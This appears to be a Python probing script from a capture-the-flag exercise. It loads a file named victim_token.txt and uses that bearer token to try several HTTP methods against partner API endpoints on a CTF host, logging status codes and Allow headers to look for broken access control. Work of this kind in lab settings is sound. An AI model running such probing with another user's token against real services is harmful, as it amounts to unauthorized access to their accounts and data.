import sys; sys.path.insert(0,"/tmp/argus_ctf_ferrymoor")
from api import call
import urllib.request, urllib.error, os
BASE="https://55ff1f81eab49bd68d17.ctfbox.net"
t=open("/tmp/argus_ctf_ferrymoor/victim_token.txt").read().strip()
def raw(method, path, body=None):
    h={"Authorization":"Bearer "+t,"Accept":"application/json"}
    data=None
    if body is not None:
        import json; data=json.dumps(body).encode(); h["Content-Type"]="application/json"
    r=urllib.request.Request(BASE+path, data=data, headers=h, method=method)
    try:
        with urllib.request.urlopen(r,timeout=15) as resp: return resp.status, dict(resp.headers), resp.read().decode()[:200]
    except urllib.error.HTTPError as e: return e.code, dict(e.headers), e.read().decode()[:200]
    except Exception as e: return "ERR",{},str(e)[:100]
for p in ["/api/partner/v1/commissions","/api/partner/v1/statement/x","/api/partner/v1/export"]:
    for m in ["OPTIONS","PUT","DELETE","PATCH","POST"]:
        s,h,b=raw(m,p,{} if m in ("POST","PUT","PATCH") else None)
        print(m,p,"->",s,"allow=",h.get("Allow"),"|",b[:120])
